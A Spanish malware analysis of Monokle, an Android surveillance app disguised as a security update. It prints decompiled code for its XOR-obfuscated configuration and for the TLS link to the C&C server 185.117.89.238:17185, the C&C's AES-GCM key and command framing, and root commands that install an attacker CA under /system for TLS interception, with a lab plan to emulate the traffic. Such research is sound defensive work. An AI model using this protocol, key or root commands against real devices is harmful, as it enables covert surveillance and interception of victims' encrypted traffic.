Monokle es una familia de "surveillanceware" desarrollado por el contratista ruso Special Technology Centre (STC). Al haber sido desarrollado en Rusia, su uso se extendió a aliados de Putin. Particularmente Lookout indica que se dirigió contra personas interesadas o relacionadas con **Ahrar al-Sham**, un grupo insurgente sirio que combatía precisamente **contra el gobierno sirio y contra Assad**.

![Captura del análisis de Monokle](<images/Monokle-Victim.png>)

La relación que [MITRE ATT&CK establece entre Monokle y T1638](https://attack.mitre.org/software/S0407/) se entiende mejor al separar dos cosas que en un primer vistazo pueden parecer la misma. El [informe técnico de Lookout sobre Monokle](https://www.lookout.com/documents/threat-reports/lookout-discovers-monokle-threat-report.pdf) describe el contexto general de la familia. La muestra  implementa una orden de C&C capaz de instalar un certificado especificado por el atacante dentro del almacén de certificados del sistema Android. Esta acción no consuma por sí sola la técnica **T1638 - Adversary-in-the-Middle**; más bien deja el dispositivo preparado para que una intercepción posterior sea aceptada como confiable. Para que realmente exista T1638, el atacante también debe conseguir situarse en medio del flujo de red o enganchar el tráfico a nivel de proceso (como ya se estudió en S0288-KeyRaider).

Por tanto, la parte observable directamente a nivel de red para esta muestra es la creación de una conexión C&C sobre TLS 1.2 hacia un puerto no estándar (se verá más adelante). El comando asociado (`InstallCertificate`) es una preparación de T1638, pero no equivale todavía al MITM. Para demostrar la técnica de forma completa conviene añadir una segunda fase: tráfico TLS de la víctima hacia un servicio legítimo redirigido a un proxy atacante que presente un certificado emitido por la CA instalada.

### Captura final del estudio

| Artefacto | Tipo | SHA-256 |
| --- | --- | --- |
| `T1638-Adversary_in_the_Middle-TLS.pcapng` | PCAPNG final | `5eb456cc4cb508448a5c6dca911cef6f0550f8a9c7a3cfec9e4ee1e485e79f27` |

El SHA-256 identifica la captura publicada, no la muestra o el simulador.

### Análisis estático de la configuración

| Artefacto | Tipo | Identificación | SHA-256 |
|---|---|---|---|
| `0a2df7bf56192efbbeb26479cd58d5ae6cb2ed0946b5a138d372b5d85373b4de.apk` | APK de Android | Paquete `com.system.security_update`; versión 9.3618-20181005_1510; API mínima 14 y objetivo 26 | `0a2df7bf56192efbbeb26479cd58d5ae6cb2ed0946b5a138d372b5d85373b4de` |

Dentro del APK aparecen dos recursos de configuración:

```text
assets/config2.acf
assets/config8261.lmt
```

El código encargado de cargar la configuración se encuentra en `com.system.security_update.SettingsParser`. El método que lee la configuración inicial es `loadStartSettings()`.

```java
private boolean loadStartSettings() {
    InputStream inputStreamOpen;
    int iAvailable;
    try {
        inputStreamOpen = App.getContext().getAssets().open(INITIAL_CONFIG_FILE);
    } catch (Exception unused) {
        inputStreamOpen = null;
    }
    ...
    return loadSettingsFromBuffer(bArr);
}
```

La función llamada a continuación es `loadSettingsFromBuffer(byte[])`. En ella se ve la operación relevante:

```java
private boolean loadSettingsFromBuffer(byte[] bArr) {
    StreamHelper.encryptDecryptBuffer(bArr);
    TMemoryBuffer tMemoryBuffer = new TMemoryBuffer(128);
    TCompactProtocol tCompactProtocol = new TCompactProtocol(tMemoryBuffer);
    try {
        tMemoryBuffer.write(bArr);
        this.mServiceSettings.agentSettings.read(tCompactProtocol);
        ...
    }
}
```

Es decir, el recurso `config2.acf` está ofuscado con XOR y después se interpreta como una estructura Thrift Compact. La rutina XOR está en `StreamHelper.encryptDecryptBuffer(byte[])`.

```java
public static void encryptDecryptBuffer(byte[] bArr) {
    if (bArr == null || bArr.length <= 0) {
        return;
    }
    for (int i = 0; i < bArr.length; i++) {
        bArr[i] = ByteHelper.intToByte(ByteHelper.byteToInt(bArr[i]) ^ XOR_MASSIVE[i % 128]);
    }
}
```

El array `XOR_MASSIVE` tiene 128 valores. Se recuperó directamente desde el `fill-array-data` del método estático `<clinit>` de `StreamHelper`. Con eso se decodificó `config2.acf`, que resultó ser el `AgentSettings` principal.

La configuración resultante es:

```text
agentId:           10
period:            30
wifiPeriod:        30
communicationMode: Socket
socketAddr:        185.117.89.238:17185
usbTunnelPort:     4091
needActivation:    0
```

El modo configurado es `Socket`, no `Email`. La muestra contiene soporte para comunicaciones por correo, con POP3/SMTP en puertos 995 y 465, pero en esta configuración concreta no se usa como canal principal. 

También se extraen las cadenas de control, las cuales se pueden ver como los posibles estados del malware. Por aclarar, no son comandos transmitidos por el canal C&C, no deben malinterpretarse.

```text
connect
delete
location
newaddress
activate
email
audio
```

El segundo recurso, `config8261.lmt`, contiene parcialmente la misma información en otro formato. Tras aplicar el mismo XOR aparecen cadenas UTF-16LE como:

```text
185.117.89.238
connect
location
activate
audio
```

No parece ser el `AgentSettings` principal usado por `SettingsParser.loadStartSettings()`, pero confirma la misma infraestructura y parte de las palabras de control.

### Certificado del canal C&C

La configuración `socketAddr` incluye un certificado X.509 en DER. La clase `NetConnector` lo usa para construir un `KeyStore` temporal y validar el certificado presentado por el servidor C&C.

```java
Certificate certificateGenerateCertificate =
    CertificateFactory.getInstance("X.509").generateCertificate(
        new ByteArrayInputStream(
            SettingsParser.getInstance()
                .getServiceSettings()
                .agentSettings
                .socketAddr
                .certificate
                .array()));
KeyStore keyStore = KeyStore.getInstance(KeyStore.getDefaultType());
keyStore.load(null, null);
keyStore.setCertificateEntry("ca", certificateGenerateCertificate);
TrustManagerFactory trustManagerFactory =
    TrustManagerFactory.getInstance(TrustManagerFactory.getDefaultAlgorithm());
trustManagerFactory.init(keyStore);
```

El certificado extraído tiene estos datos:

```text
Subject:  CN=TEST,O=X,ST=X,C=XX
Issuer:   CN=TEST,O=X,ST=X,C=XX
Serial:   0x97f0746f5ec596ce
SHA256:   8f704e77810d3b9858f7fb99e28c6b5c915505b72012391dba8e1b8d5f3f11bc
NotBefore: 2017-12-14 12:05:03 UTC
NotAfter:  2026-03-02 12:05:03 UTC
```

El certificado dejó de ser válido el 2 de marzo de 2026, por lo que actualmente está expirado. Aun así, el código ignora explícitamente excepciones de expiración y de certificado todavía no válido:

```java
public void checkServerTrusted(X509Certificate[] x509CertificateArr, String str)
        throws CertificateException {
    try {
        x509TrustManager.checkServerTrusted(x509CertificateArr, str);
    } catch (CertificateExpiredException | CertificateNotYetValidException unused) {
    } catch (CertificateException e) {
        ...
        throw e;
    }
}
```

En TLS, el servidor no solo presenta el certificado: también debe demostrar que posee la clave privada asociada a la clave pública del certificado, por ejemplo firmando los parámetros efímeros en un handshake ECDHE_RSA o usando la privada en un intercambio RSA clásico.

Por tanto, tener el certificado completo no permite levantar un servidor TLS que pueda formar una comunicación extremo a extremo, puesto que nos faltan parámetros criptográficos del panel C&C original. Si se quisiera ejecutar el APK contra infraestructura controlada, habría que parchear el APK, modificando `config2.acf` con nuestro certificado de confianza, volver a calcular el XOR y empaquetar. La realidad es que todo este proceso puede resultar tedioso. Si el análisis estático resulta en información clara del funcionamiento a nivel de red de la muestra, es viable decantarse por una emulación completa en Python.

### Creación de la conexión C&C

La conexión se crea en `NetConnector.connect()`.

```java
public static boolean connect() {
    if (!checkConnectionAvailable()) {
        return false;
    }
    try {
        switch (SettingsParser.getInstance()
                .getServiceSettings()
                .agentSettings
                .communicationMode) {
            case Socket:
                if (!CreateSslConnection()) {
                    return false;
                }
                break;
            case Email:
                if (!EmailManager.isInitialized()) {
                    EmailManager.initialize();
                }
                break;
            default:
                return false;
        }
        sWasConnected = true;
        return true;
    } catch (Exception e) {
        ...
        return false;
    }
}
```

Para el modo `Socket`, se llama a `CreateSslConnection()`. La parte más importante es:

```java
sTcpSocket = (SSLSocket) sSLContext2
    .getSocketFactory()
    .createSocket(
        SettingsParser.getInstance().getServiceSettings().agentSettings.socketAddr.addr,
        SettingsParser.getInstance().getServiceSettings().agentSettings.socketAddr.port);
sTcpSocket.setEnabledProtocols(new String[]{"TLSv1.2"});
sTcpSocket.setSoTimeout(ServiceEngine.SocketTimeout);
sTcpSocket.setUseClientMode(true);
sTcpSocket.startHandshake();
```

Por tanto, el flujo de red base es:

```text
Sentido: Víctima al C2
TCP connect 185.117.89.238:17185
TLSv1.2 handshake
```

### Registro del agente

El flujo de ejecución principal se encuentra en `SessionManager.run()`.

```java
public void run() throws Throwable {
    Logger.log("run {");
    isRunning.set(true);
    if (!needStopSession()) {
        try {
            if (connectAndRegisterOnServer()) {
                activeSession();
            } else {
                disconnectFromServer();
            }
        } catch (Exception e) {
            Logger.logException(e);
        }
    }
    ...
}
```

Tras crear el socket TLS, el método `connectAndRegisterOnServer()` genera el registro inicial.

```java
Protocol.TRequestData tRequestData = new Protocol.TRequestData();
if (!Protocol.generateAgentRegistration(tRequestData)
        || NetConnector.sendDataBlock(tRequestData.Data) != 0) {
    return false;
}
```

La función `Protocol.generateAgentRegistration()` serializa un objeto `AgentRegistration` usando Thrift Compact. Esto es algo conocido y que lookout ya presentó en su [informe](https://www.lookout.com/documents/threat-reports/lookout-discovers-monokle-threat-report.pdf). Thrift genera una representación binaria donde cada campo se identifica por un número, un tipo y un valor. En el protocolo Compact, los enteros se codifican como varint con zig-zag, los strings y binarios llevan longitud varint, y cuando los identificadores de campo son próximos se guarda solo la diferencia respecto al campo anterior. Todo esto se puede analizar más en detalle en el [repositorio](https://github.com/apache/thrift/blob/master/doc/specs/thrift-compact-protocol.md). Lo positivo en este caso es que se use un formato conocido de servicios WEB, lo que facilita la emulación completa en Python.

Este primer mensaje solo va protegido por el TLS exterior.

```java
AgentRegistration agentRegistration = new AgentRegistration();
agentRegistration.setDeviceId(
    SettingsParser.getInstance().getServiceSettings().deviceId);
agentRegistration.setAgentId(
    SettingsParser.getInstance().getServiceSettings().agentSettings.agentId);
agentRegistration.setIsWifi(NetConnector.checkWifiConnectionAvailable());
agentRegistration.write(tCompactProtocol);
int length = tMemoryBuffer.length();
byte[] array = tMemoryBuffer.getArray();
StreamHelper.writeUnsignedIntLE(byteArrayOutputStream, length);
byteArrayOutputStream.write(array, 0, length);
```

A nivel de estructura:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 20, "rowHeight": 50, "showBits": false}}}%%
packet
    +8: "uint32_le length (4 B)"
    +24: "TCompactProtocol AgentRegistration (variable)"
```

El objeto contiene:

```text
deviceId
agentId
isWifi
```

El `agentId` de esta muestra es `10`. El `deviceId` no está en `config2.acf`; lo inicializa y persiste el servicio en tiempo de ejecución.

Con los tres campos presentes, los identificadores son:

| Estructura          | Identificador Thrift | Campo      | Tipo     |
| ------------------- | -------------------: | ---------- | -------- |
| `AgentRegistration` |                    1 | `deviceId` | `string` |
| `AgentRegistration` |                    2 | `agentId`  | `i32`    |
| `AgentRegistration` |                    3 | `isWifi`   | `bool`   |

### Cifrado de mensajes de comando

Después del registro, `SessionManager.activeSession()` entra en un bucle de lectura de comandos:

```java
while (!needStopSession() && ...) {
    int serverResponse = readServerResponse();
    ...
    if (serverResponse == 0) {
        if (taskInfo.baseSystem.taskType == TaskType.NoCommands) {
            break;
        }
        int iProcessCommandTask = processCommandTask();
        ...
        if (sendAgentResponse() == 102) {
            break;
        }
    }
}
```

El comando entrante se lee con `readServerResponse()`.

```java
int iCheckServerResponseWasRead =
    Protocol.checkServerResponseWasRead(byteArrayOutputStream);
if (iCheckServerResponseWasRead == 1) {
    byte[] byteArray = byteArrayOutputStream.toByteArray();
    int serverResponse = Protocol.parseServerResponse(
        StreamHelper.decryptPacketAES(byteArray),
        taskInfo);
    ...
}
```

Primero comprueba que se haya recibido el paquete completo. La función usa los dos primeros bytes como longitud little-endian.

```java
return byteArrayOutputStream.size()
    >= StreamHelper.readUnsignedShort(byteArray[0], byteArray[1]) + 2
    ? 1
    : 0;
```

Por tanto, el servidor manda comandos con este formato:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 25, "rowHeight": 50, "showBits": false}}}%%
packet
    +6: "uint16_le encrypted_length (2 B)"
    +8: "IV (16 B)"
    +12: "AES-GCM ciphertext (variable)"
    +6: "Tag (16 B)"
```

La función `StreamHelper.decryptPacketAES(byte[])` confirma el formato:

```java
byte[] iv = Arrays.copyOfRange(bArr, 2, 18);
byte[] aad = IntToByteArray(bArr.length - 2);
gCMBlockCipher.init(false,
    new AEADParameters(
        new KeyParameter(transportCrypto.aesGcm.key.array()),
        128,
        iv,
        aad));
gCMBlockCipher.processBytes(
    bArr,
    18,
    (bArr.length - 16) - 2,
    bArr2,
    0);
```

La clave AES-GCM extraída de la configuración es:

```text
2bd83e10e88ecf922314bac8ff1ce7bf603ae511de7aab8744e727ef48a3adfe
```

El texto claro del comando, tras AES-GCM, vuelve a ser una estructura con longitud y Thrift Compact:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 30, "rowHeight": 50, "showBits": false}}}%%
packet
    +6: "uint16_le thrift_length (2 B)"
    +26: "TCompactProtocol ServerCommand (variable)"
```

Las órdenes viajaran dentro de ServerCommand. El identificador de cada campo está definido en las clases generadas del APK. `TCompactProtocol` lo codifica junto al tipo y, cuando se encuentra próximo al identificador anterior, representa únicamente la diferencia entre ambos. Para nuestro objetivo (la instalación de un certificado), el ServerCommand sería:

| Estructura                             | Identificador Thrift | Campo                | Tipo o valor                                |
| -------------------------------------- | -------------------: | -------------------- | ------------------------------------------- |
| `ServerCommand`                        |                    1 | `category`           | `i32`; `TaskCategory.BaseSystemTask = 0`    |
| `ServerCommand`                        |                  100 | `baseSystem`         | `ServerCommand_BaseSystem`                  |
| `ServerCommand_BaseSystem`             |                    1 | `taskId`             | `i32`                                       |
| `ServerCommand_BaseSystem`             |                    2 | `taskType`           | `i32`; `TaskType.InstallCertificate = 1019` |
| `ServerCommand_BaseSystem`             |                    3 | `timestamp`          | `i64`; tiempo Unix                          |
| `ServerCommand_BaseSystem`             |                  126 | `installCertificate` | `BaseSystemCommand_InstallCertificate`      |
| `BaseSystemCommand_InstallCertificate` |                    1 | `filename`           | `string`                                    |
| `BaseSystemCommand_InstallCertificate` |                    2 | `certificate`        | Binario DER                                 |

La respuesta del agente malware se genera con `sendAgentResponse()`.

```java
m_agentResponse.write(tCompactProtocol);
int length = tMemoryBuffer.length();
byte[] array = tMemoryBuffer.getArray();
StreamHelper.writeUnsignedIntLE(byteArrayOutputStream, length);
byteArrayOutputStream.write(array, 0, length);
NetConnector.sendDataBlock(
    StreamHelper.encryptPacketAES(
        byteArrayOutputStream.toByteArray(),
        byteArrayOutputStream.size()));
```

La función `encryptPacketAES(byte[], int)` usa este formato:

```java
int length = iv.length + plaintext_length + 16;
byte[] out = new byte[length + 5];
System.arraycopy(IntToByteArray(length), 0, out, 0, 4);
out[4] = 1;
System.arraycopy(iv, 0, out, 5, iv.length);
```

A nivel de bytes:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 30, "rowHeight": 50, "showBits": false}}}%%
packet
    +6: "uint32_le encrypted_length (4 B)"
    +2: "0x01 (1 B)"
    +8: "IV (16 B)"
    +10: "AES-GCM ciphertext (variable)"
    +6: "Tag (16 B)"
```

El AAD (Additional Authenticated Data) usado por AES-GCM en respuestas es:

```mermaid
%%{init: {"packet": {"bitsPerRow": 32, "bitWidth": 30, "rowHeight": 50, "showBits": false}}}%%
packet
    +8: "uint32_le encrypted_length (4 B)"
    +4: "0x01 (1 B)"
```

La respuesta correcta mínima para `InstallCertificate`, cuando el malware no informa error, no contiene un campo explícito de éxito. El método `processCommandTask()` crea un `AgentResponse`, fija `category = BaseSystemTask`, crea `baseSystem`, copia el `taskId` de la orden y solo añade `baseSystem.error` si el código de retorno es distinto de `0` y no es respuesta parcial. Por tanto, la respuesta mínima contiene:

| Estructura | Identificador Thrift | Campo | Tipo o valor |
|---|---:|---|---|
| `AgentResponse` | 1 | `category` | `i32`; `TaskCategory.BaseSystemTask = 0` |
| `AgentResponse` | 100 | `baseSystem` | `AgentResponse_BaseSystem` |
| `AgentResponse_BaseSystem` | 1 | `taskId` | `i32` |

### Comando InstallCertificate

La técnica T1638 está vinculada a la capacidad de instalar certificados atacantes. Tras llegar el comando descripto anteriormente, se procede a intentar instalar. En esta muestra, eso aparece como una tarea C&C en `TaskType`.

```java
case 1019:
    return InstallCertificate;
```

En `SessionManager.processCommandTask()` se llama al método asociado:

```java
case InstallCertificate:
    callsList = installCertificate();
    break;
```

La implementación está en `SessionManager.installCertificate()`.

```java
private static int installCertificate() {
    BaseSystemCommand_InstallCertificate cmd =
        taskInfo.baseSystem.installCertificate;
    if (cmd == null) {
        return Protocol.TErrorType.PROTOCOL_FIELD_MISSING;
    }
    try {
        Logger.log("Install certificate: " + cmd.filename);
        if (!ServiceEngine.isRootAvailable()) {
            return Protocol.TErrorType.NOT_SUPPORTED;
        }
        File file = new File(App.getContext().getCacheDir(), cmd.filename);
        FileOutputStream fileOutputStream = new FileOutputStream(file);
        fileOutputStream.write(cmd.certificate.array());
        fileOutputStream.close();
        ...
    }
}
```

La estructura Thrift que recibe el malware (tras deserializar completamente la estructura de `InstallCertificate` ya desarrollada antes) es `BaseSystemCommand_InstallCertificate`.

```text
BaseSystemCommand_InstallCertificate(
    filename: <nombre del fichero de certificado>,
    certificate: <bytes DER>
)
```

Después de escribir el certificado temporalmente, usa root para modificar `/system`.

```java
RootHelper.getInstance().executeRootCommand("mount -o rw,remount /system");
boolean copied = RootHelper.getInstance().ddCopyFile(
    file.getAbsolutePath(),
    "/system/etc/security/cacerts/" + cmd.filename);
RootHelper.getInstance().deleteFile(file);
if (!copied) {
    return 100;
}
RootHelper.getInstance().executeRootCommand(
    "chmod 644 /system/etc/security/cacerts/" + cmd.filename);
RootHelper.getInstance().executeRootCommand(
    "chown root:root /system/etc/security/cacerts/" + cmd.filename);
RootHelper.getInstance().setSecurityContext(
    new File("/system/etc/security/cacerts/", cmd.filename),
    securityContext);
```

El nombre del fichero debe seguir el formato que Android espera en `/system/etc/security/cacerts/`, normalmente el hash OpenSSL del sujeto con sufijo `.0`, por ejemplo:

```text
<subject_hash_old>.0
```

### Qué ocurre tras instalar el certificado

En este punto es donde esta muestra se diferencia de casos como KeyRaider. KeyRaider interceptaba `SSLRead` y `SSLWrite` en el proceso `itunesstored`, por lo que la intercepción ocurría dentro del propio proceso de la víctima. En Monokle, con el código observado, el malware no engancha las primitivas TLS de otros procesos; solo instala una CA confiable.

La CA instalada resuelve el problema de confianza del certificado falso. No resuelve el problema de encaminamiento. El descifrado ocurriría en la infraestructura MITM externa, no dentro del proceso Monokle. La pregunta entonces es cómo se fuerza en la vida real que el tráfico pase por el proxy. Este aspecto abre un rango de estudio muy amplio, ya que existen múltiples mecanismos mediante los que un adversario puede situarse en posición de _man-in-the-middle_. Sin embargo, no es necesario profundizar en el mecanismo concreto de encaminamiento: a efectos de demostrar T1638, basta con representar al adversario como intermediario entre la víctima y un servicio legítimo, estableciendo dos sesiones TLS independientes y presentando a la víctima un certificado firmado por la CA previamente instalada por Monokle.

### Secuencia comunicativa

Para ejemplificar T1638 se selecciona un flujo comunicativo con Oracle. El diagrama de paso de mensajes de la fase C&C quedaría (tras el TLSv1.2 ServerHello se asume que lo restante también es TLS):

```mermaid
sequenceDiagram
    participant M as Malware / víctima
    participant C as C2 Monokle
    participant A as Adversario / Proxy MITM
    participant O as www.oracle.com

    M->>C: TCP connect 185.117.89.238:17185
    M->>C: TLSv1.2 ClientHello
    C->>M: TLSv1.2 ServerHello + certificado C2
    M->>C: uint32_le + TCompact AgentRegistration

    C->>M: AES-GCM(ServerCommand InstallCertificate)
    Note over M: Instala la CA atacante en /system/etc/security/cacerts/
    M->>C: AES-GCM(AgentResponse)

    Note over M,O: Inicio de la fase Adversary-in-the-Middle

    M->>A: TCP/443 hacia 185.117.89.238
    M->>A: TLS ClientHello - SNI www.oracle.com
    A->>M: Certificado www.oracle.com firmado por la CA instalada
    Note over M,A: Sesión TLS 1 terminada por el adversario

    A->>O: TCP/443 hacia 23.208.220.69
    A->>O: TLS ClientHello - SNI www.oracle.com
    O->>A: Certificado legítimo de www.oracle.com
    Note over A,O: Sesión TLS 2 independiente

    M->>A: Tráfico HTTPS destinado a www.oracle.com
    A->>O: Reenvío de la petición HTTPS
    O->>A: Respuesta HTTPS
    A->>M: Reenvío de la respuesta HTTPS
```

El comando que nos interesa forzar es:

```text
ServerCommand(
    category: BaseSystemTask,
    baseSystem: ServerCommand_BaseSystem(
        taskId: <id>,
        taskType: InstallCertificate,
        timestamp: <timestamp>,
        installCertificate: BaseSystemCommand_InstallCertificate(
            filename: "<hash>.0",
            certificate: <DER de CA atacante>
        )
    )
)
```

El valor de `TaskType.InstallCertificate` es 1019.

### Laboratorio de generación del PCAP

Los roles han sido configurados tal que así:

| Entidad                  | Dirección y servicio                          | Procedencia                                                                                                                                                                                                                                                                                                                                                                                                   |
| ------------------------ | --------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Víctima emulada          | `10.40.7.10`                                  | Dirección privada asignada al cliente dentro de la topología aislada.                                                                                                                                                                                                                                                                                                                                         |
| Infraestructura Monokle  | `185.117.89.238:17185` y `185.117.89.238:443` | TCP/17185 es el extremo almacenado en `socketAddr` dentro de `config2.acf`; la IP también figura entre la infraestructura publicada por [Lookout](https://www.lookout.com/documents/threat-reports/lookout-discovers-monokle-threat-report.pdf). El laboratorio reutiliza esa entidad para el proxy TCP/443, pero no presenta esta segunda función como un servicio observado históricamente en la dirección. |
| Servicio HTTPS de origen | `23.208.220.69:443`                           | Respuesta A de `www.oracle.com` obtenida el 20 de agosto de 2026 a través de su distribución legítima.                                                                                                                                                                                                                                                                                                        |


